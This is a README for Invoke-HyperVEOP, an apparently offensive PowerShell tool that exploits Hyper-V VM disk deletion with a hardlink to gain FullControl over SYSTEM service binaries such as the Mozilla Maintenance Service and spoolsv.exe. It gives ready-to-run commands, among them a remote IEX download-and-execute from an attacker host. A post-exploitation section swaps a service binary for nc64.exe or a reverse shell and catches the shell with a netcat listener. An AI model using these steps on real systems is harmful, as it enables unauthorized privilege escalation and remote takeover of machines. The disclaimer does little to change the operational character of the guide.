# Invoke-HyperVEOP

PowerShell implementation of the Hyper-V Administrator EOP technique by **@decoder_it** & **@padovah4ck**.

---

## Description

Members of the **Hyper-V Administrators** group can gain `FullControl` over arbitrary files on the system — including protected service binaries running as `SYSTEM` — by abusing the way Hyper-V handles VHD disk deletion.

The technique works by:
1. Creating a temporary Hyper-V VM with a VHD disk located in the current user's Documents folder
2. Deleting the VHD file
3. Replacing it with a **hardlink** pointing to the target file (using `NtSetInformationFile`, which doesn't require write access to the target)
4. Deleting the VM — Hyper-V grants the user `FullControl` over the hardlinked file during cleanup

---

## Requirements

- Current user must be a member of **Hyper-V Administrators**
- Hyper-V must be **installed and enabled**
- At least one **VM Switch** must exist
- PowerShell with sufficient execution policy

---

## Usage

### Load remotely
```powershell
IEX(IWR -usebasicparsing http://<attacker_ip>/Invoke-HyperVEOP.ps1)
```

### Load locally
```powershell
. .\Invoke-HyperVEOP.ps1
```

### Run
```powershell
Invoke-HyperVEOP -TargetFile "<path_to_target>" -VMName "<temp_vm_name>"
```

### Get Help
```powershell
Get-Help Invoke-HyperVEOP -Full
Get-Help Invoke-HyperVEOP -Examples
```

---

## Parameters

| Parameter | Required | Description |
|-----------|----------|-------------|
| `-TargetFile` | Yes | Full path to the file you want `FullControl` over |
| `-VMName` | Yes | Name for the temporary VM (auto-deleted after exploit) |

---

## Examples

### Mozilla Maintenance Service (common target)
```powershell
Invoke-HyperVEOP -TargetFile "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe" -VMName "testEOP"
```

### Print Spooler
```powershell
Invoke-HyperVEOP -TargetFile "C:\Windows\System32\spoolsv.exe" -VMName "testEOP"
```

---

## Post-Exploitation

Once `FullControl` is granted, overwrite the target binary with a reverse shell or `nc64.exe`:

```powershell
# Option 1 - copy nc64
copy C:\tmp\nc64.exe "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# Option 2 - copy a compiled reverse shell
copy C:\tmp\revshell.exe "C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe"

# Trigger execution by starting the service
Start-Service MozillaMaintenance
```

Catch the shell:
```bash
rlwrap -cAr nc -lnvp 4444 -s <attacker_ip>
```

---

## Expected Output

```
[+] Path: c:\users\hypervisor\documents\
[+] Target: C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe
[+] VHD Disk: c:\users\hypervisor\documents\testEOP.vhdx
[+] Removing existing disk...
[+] Creating VM...
[+] Removing disk...
[+] Creating hardlink: c:\users\hypervisor\documents\testEOP.vhdx -> C:\Program Files (x86)\Mozilla Maintenance Service\maintenanceservice.exe
[+] Removing VM...
[+] New perms on target:

Path   : ...maintenanceservice.exe
Owner  : BUILTIN\Administrators
Access : BUILTIN\Administrators Allow  FullControl
         NT AUTHORITY\SYSTEM Allow  FullControl
         VISOR\hypervisor Allow  FullControl
```

---

## References

- Original research: https://github.com/decoder-it/Hyper-V-admin-EOP
- Blog post: https://decoder.cloud/2020/01/20/from-hyper-v-admin-to-system/
- NtSetInformationFile hardlink technique: https://googleprojectzero.blogspot.com/2015/12/between-rock-and-hard-link.html


---

## ⚠️ Disclaimer

For educational and authorized testing only. Use only with explicit permission. The authors assume no liability for misuse.

---

## Author

- :skull: **B5null**
